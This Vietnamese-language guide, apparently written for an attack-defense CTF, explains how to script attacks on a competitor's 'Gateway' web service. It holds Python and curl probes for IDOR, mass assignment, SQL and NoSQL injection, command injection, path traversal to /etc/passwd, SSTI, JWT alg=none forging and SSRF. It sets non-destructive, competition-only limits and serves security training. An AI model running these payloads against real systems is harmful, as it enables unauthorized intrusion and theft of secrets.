# Gateway (9200) — Hướng dẫn viết script khai thác

> **Phạm vi và nguyên tắc:** chỉ áp dụng trong giai đoạn A-D với Gateway của đội khác; chỉ thu thập thông tin/flag, không sửa/xoá dữ liệu, không làm restart/crash service, không DoS/flood. Test payload trên môi trường local trước khi gửi tới đội khác. Không dùng AI/LLM trong giờ thi. Gateway **không có flag tấn công** (node phi-offense) — vai trò chính khi khai thác Gateway là lấy thông tin, hiểu luồng `order/ref/lot/stage`, tìm endpoint/credential để đi tiếp Ember/Depot/Vault và ghi bằng chứng cho báo cáo.

---

## 1. Mục tiêu khai thác Gateway

- Liệt kê route/method/schema JSON để hiểu API.
- Tìm lỗi xác thực/phân quyền (missing auth, IDOR), mass assignment, injection (SQL/NoSQL/command), SSRF, path traversal, SSTI, JWT/session yếu, lỗi debug/lộ thông tin.
- Tìm dữ liệu/secret/credential/danh sách endpoint nội bộ dùng cho các node sau.
- Không tốn quá nhiều thời gian nếu Gateway không lộ thông tin hữu ích; ưu tiên săn flag ở Ember/Depot/Vault.

---

## 2. Bộ khung client HTTP

```python
import json
import re
import time
import requests

FLAG_RE = re.compile(r"W1\{[^{}\r\n]+\}")


def http_request(method: str, url: str, **kwargs):
    """Gửi 1 request gọn, có timeout, không tự redirect, không raise."""
    kwargs.setdefault("timeout", 5)
    kwargs.setdefault("allow_redirects", False)
    try:
        r = requests.request(method, url, **kwargs)
        return r.status_code, dict(r.headers), r.text
    except requests.RequestException as e:
        return None, {}, repr(e)


def show(label: str, status, text: str, limit: int = 300):
    print(f"[{label}] status={status} body={text[:limit]!r}")
```

Lưu ý: `allow_redirects=False` tránh việc client tự đi theo redirect ngoài phạm vi; không gửi request song song ồ ạt.

---

## 3. Trinh sát endpoint và giao thức

### 3.1. Thử nhanh bằng curl

```bash
BASE=http://10.60.N.10:9200
curl -sS -i "$BASE/"
curl -sS -i "$BASE/health"
curl -sS -i "$BASE/orders"
curl -sS -i "$BASE/orders?id=1"
curl -sS -i "$BASE/docs"
curl -sS -i "$BASE/openapi.json"
curl -sS -i "$BASE/robots.txt"
curl -sS -i -X OPTIONS "$BASE/"
```

Quan sát: mã trạng thái, header (`Server`, `X-Powered-By`, `Content-Type`), thông báo lỗi, cấu trúc JSON trả về.

### 3.2. Script liệt kê route/method

```python
BASE = "http://127.0.0.1:9200"   # đổi sang IP đội khác khi A-D

CANDIDATE_PATHS = [
    "/", "/health", "/orders", "/orders/1", "/api/orders", "/api/v1/orders",
    "/docs", "/openapi.json", "/swagger", "/robots.txt", "/debug", "/metrics",
]

for path in CANDIDATE_PATHS:
    st, headers, text = http_request("GET", BASE + path)
    print(f"{path:20s} -> {st} {headers.get('Content-Type','')} {text[:120]!r}")
    time.sleep(0.05)

# Kiểm tra method được phép (dùng OPTIONS hoặc gửi method nhẹ)
for method in ("OPTIONS", "HEAD"):
    st, headers, text = http_request(method, BASE + "/")
    print(method, st, headers.get("Allow"), headers.get("Access-Control-Allow-Methods"))
```

- Nếu tài liệu đề có danh sách route, dùng danh sách đó thay vì đoán nhiều.
- Ghi lại các route trả 200/201/204 và schema JSON của từng route để dùng cho các bước sau.

---

## 4. Kiểm tra xác thực, IDOR, mass assignment

### 4.1. Missing auth / IDOR

```python
def probe_access(base: str, paths: list[str], headers_list: list[dict | None]):
    for hdrs in headers_list:
        for path in paths:
            st, _, text = http_request("GET", base + path, headers=hdrs or {})
            print(f"headers={bool(hdrs)} path={path} -> {st} {text[:160]!r}")
            time.sleep(0.05)

# Ví dụ: so sánh có/không có Authorization, rồi đổi ID tuần tự có giới hạn
probe_access(BASE, ["/orders?id=1", "/orders?id=2", "/orders?id=3"], [None, {"Authorization": "Bearer test"}])
```

- Nếu đã có token hợp lệ của đội (từ luồng bình thường), thử đổi `id` sang ID khác (1–20) xem có đọc được đơn không thuộc quyền không.
- Thử bỏ header `Authorization`, thay bằng token rỗng, token sai, hoặc sửa payload JWT (xem mục 8).
- Không brute-force token/ID số lượng lớn gây tải; chỉ thử số lượng nhỏ có mục đích.

### 4.2. Mass assignment / overposting

```python
def probe_mass_assignment(base: str, path: str, base_body: dict, extra_fields: dict[str, object]):
    for field, value in extra_fields.items():
        body = dict(base_body)
        body[field] = value
        st, _, text = http_request("POST", base + path, json=body)
        print(f"extra={field}:{value!r} -> {st} {text[:200]!r}")
        time.sleep(0.05)

base_order = {"ref": "ORD-1001", "item": "widget"}
extra = {
    "role": "admin",
    "is_admin": True,
    "status": "paid",
    "price": 0,
    "total": 0,
    "owner_id": 1,
}
probe_mass_assignment(BASE, "/orders", base_order, extra)
```

- Nếu schema yêu cầu field khác, sửa `base_order` cho đúng theo tài liệu/source.
- Quan sát response và thử đọc lại đơn để xem field nhạy cảm có bị thay đổi không.

---

## 5. Kiểm tra SQL injection / NoSQL injection

### 5.1. SQL injection

Quy trình:
1. Gửi ký tự đặc biệt (`'`, `"`, `\`) vào từng tham số, quan sát lỗi 500/khác thường hoặc thay đổi kết quả.
2. Thử biểu thức boolean đúng/sai (`AND 1=1` vs `AND 1=2`).
3. Nếu nghi ngờ, xác định số cột bằng `ORDER BY n` hoặc `UNION SELECT ...`.
4. Đọc dữ liệu cần thiết (ví dụ bảng chứa secret) với payload phù hợp loại DB.

```python
import urllib.parse

def sqli_probe(base: str, path: str, param: str, payloads: list[str]):
    for payload in payloads:
        url = f"{base}{path}?{param}=" + urllib.parse.quote(payload)
        st, _, text = http_request("GET", url)
        print(f"payload={payload!r} -> {st} {text[:220]!r}")
        time.sleep(0.05)

payloads = [
    "1",
    "1'",
    '1"',
    "1 AND 1=1",
    "1 AND 1=2",
    "1' OR '1'='1",
    "1' ORDER BY 1--",
    "1' ORDER BY 2--",
    "1' ORDER BY 3--",
]
sqli_probe(BASE, "/orders", "id", payloads)
```

Gợi ý payload theo loại DB (chỉ dùng khi đã xác định cột):
- SQLite/MySQL/PostgreSQL: `0 UNION SELECT 1,secret,secret FROM secrets--` / `-1 UNION SELECT ...`.
- MySQL comment: `-- ` (có dấu cách) hoặc `#`.
- PostgreSQL: `--`, ép kiểu `::text`.
- Thử đọc bảng/đối tượng chứa dữ liệu nhạy cảm mà tài liệu/source gợi ý; không đoán mò hàng trăm payload.

### 5.2. NoSQL injection (nếu backend là MongoDB/JSON query)

```python
def nosqli_probe(base: str, path: str, param: str):
    values = [
        {"$ne": None},
        {"$gt": ""},
        {"$regex": ".*"},
    ]
    for v in values:
        st, _, text = http_request("GET", base + path, params={param: json.dumps(v)})
        print(f"value={v} -> {st} {text[:200]!r}")
        time.sleep(0.05)
```

- Với body JSON, gửi object thay cho string (ví dụ `{"user": {"$ne": null}, "pass": {"$ne": null}}`) tại endpoint đăng nhập/lọc.
- Nếu backend ép kiểu string, kỹ thuật này sẽ không tác dụng — chuyển sang hướng khác.

---

## 6. Command injection, path traversal, SSTI

### 6.1. Command injection

Dùng ở các field text có thể đi vào shell/xử lý file: `note`, `ref`, `name`, `export`, `report`, `callback`…

```python
INJECTION_PAYLOADS = [
    "; echo PWNED",
    "$(echo PWNED)",
    "`echo PWNED`",
    "| echo PWNED",
    "&& echo PWNED",
]

def probe_injection(base: str, path: str, field: str, base_body: dict, payloads: list[str]):
    for p in payloads:
        body = dict(base_body)
        body[field] = f"x{p}"
        st, _, text = http_request("POST", base + path, json=body)
        hit = "PWNED" in text
        print(f"{field}={body[field]!r} -> {st} hit={hit} {text[:160]!r}")
        time.sleep(0.05)
```

- Nếu output không phản hồi trong response, thử blind: `; sleep 2` (chỉ trên local trước; tránh spam sleep trên remote).
- Không dùng payload phá hoại (`rm`, `kill`, ghi đè file…) trên service đối thủ.

### 6.2. Path traversal / đọc file

```python
TRAVERSAL_PAYLOADS = [
    "../../../../etc/passwd",
    "..%2f..%2f..%2f..%2fetc%2fpasswd",
    "....//....//....//....//etc/passwd",
    "/etc/passwd",
    "..\\..\\..\\..\\etc\\passwd",
]

def probe_traversal(base: str, path: str, param: str, payloads: list[str]):
    for p in payloads:
        st, _, text = http_request("GET", base + path, params={param: p})
        print(f"{param}={p!r} -> {st} {text[:180]!r}")
        time.sleep(0.05)
```

- Khi có tài liệu/source, tìm đường dẫn tương đối tới file flag/chứa secret thay vì chỉ `/etc/passwd`.
- Không ghi/upload file lên service đối thủ.

### 6.3. SSTI và deserialization

```python
SSTI_PAYLOADS = ["{{7*7}}", "${7*7}", "<%= 7*7 %>", "{{config}}", "${env}"]

for p in SSTI_PAYLOADS:
    st, _, text = http_request("POST", BASE + "/orders",
                               json={"ref": "ORD-1001", "item": p})
    print(repr(p), st, "49" in text, text[:150])
```

- Nếu response chứa `49`, có thể là SSTI — đọc source để biết template engine và payload phù hợp.
- Không gửi payload thực thi lệnh/ghi file tới service đối thủ nếu chưa xác định an toàn.

---

## 7. Kiểm tra JWT / session / lỗi debug

```python
import base64

def decode_jwt_parts(token: str):
    parts = token.split(".")
    out = []
    for part in parts[:2]:
        pad = part + "=" * (-len(part) % 4)
        try:
            out.append(base64.urlsafe_b64decode(pad.encode()).decode("utf-8", "replace"))
        except Exception as e:
            out.append(repr(e))
    return out

# Thử header alg=none (chỉ thay header, giữ payload, bỏ chữ ký)
def alg_none_variants(token: str):
    parts = token.split(".")
    if len(parts) != 3:
        return []
    header = base64.urlsafe_b64encode(b'{"alg":"none","typ":"JWT"}').decode().rstrip("=")
    return [f"{header}.{parts[1]}.", f"{header}.{parts[1]}"]
```

- Kiểm tra các endpoint/route trả thông tin debug, stack trace, cấu hình, `/metrics`, `/actuator`, `/debug`; chỉ đọc, không gửi payload phá hoại.
- JWT: thử `alg=none`, sửa payload (nếu chữ ký không được kiểm tra), secret yếu bằng wordlist nhỏ trên local.

---

## 8. SSRF (kiểm tra thận trọng)

- Chỉ kiểm tra với URL trỏ tới listener do đội bạn kiểm soát trong phạm vi được phép, hoặc URL nội bộ an toàn theo hướng dẫn đề.
- **Không** trỏ SSRF vào `imds`, scoreboard, submission, OpenVPN/Cloudflare hay hạ tầng giảng viên.
- Quan sát phản hồi khác biệt (thời gian, nội dung, mã lỗi) để xác nhận server có fetch URL hay không.

```python
def probe_ssrf(base: str, path: str, field: str, urls: list[str]):
    for u in urls:
        st, _, text = http_request("POST", base + path, json={field: u})
        print(f"{field}={u!r} -> {st} {text[:200]!r}")
        time.sleep(0.1)
```

- Nếu phát hiện SSRF, chỉ dùng để hiểu luồng nội bộ/ghi nhận lỗi trong báo cáo; không lạm dụng để tấn công hạ tầng phụ trợ.

---

## 9. Script tổng hợp kiểm tra Gateway

```python
#!/usr/bin/env python3
"""Khung kiểm tra nhanh Gateway — chỉ dùng phạm vi cuộc thi, không phá hoại."""
import re, time, urllib.parse, requests

FLAG_RE = re.compile(r"W1\{[^{}\r\n]+\}")

def get(url, **kw):
    kw.setdefault("timeout", 5)
    kw.setdefault("allow_redirects", False)
    try:
        return requests.request("GET", url, **kw)
    except requests.RequestException as e:
        print("[!]", url, e)
        return None

def main(host: str, port: int = 9200):
    base = f"http://{host}:{port}"
    checks = [
        ("health", base + "/health"),
        ("root", base + "/"),
        ("orders", base + "/orders?id=1"),
    ]
    for name, url in checks:
        r = get(url)
        if r is not None:
            print(f"[{name}] {r.status_code} {r.text[:200]!r}")
            for f in FLAG_RE.findall(r.text):
                print("[FLAG?]", f)
        time.sleep(0.05)

    # Gợi ý: thêm các bước probe SQLi/IDOR/mass assignment ở trên theo tài liệu đề.

if __name__ == "__main__":
    main("127.0.0.1")
```

---

## 10. Trình tự thao tác và ghi chú

1. Đọc tài liệu/source Gateway trước để biết route, schema, auth; không đoán mò nhiều.
2. Chạy script trinh sát; lưu lại route/schema/header phản hồi vào ghi chú bằng chứng.
3. Thử lần lượt các nhóm lỗi ưu tiên: auth/IDOR → mass assignment → SQLi/NoSQLi → command injection/path traversal → SSTI/JWT/debug.
4. Nếu tìm được secret/credential/endpoint nội bộ, ghi rõ vào ghi chú để dùng cho Ember/Depot/Vault.
5. Gateway không có flag ATK: không dành quá nhiều thời gian; quay lại Ember/Depot/Vault nếu chưa có exploit.
6. Mọi thông tin phát hiện ghi vào bằng chứng báo cáo (thời gian, URL, payload, phản hồi); không chia sẻ ra ngoài đội.
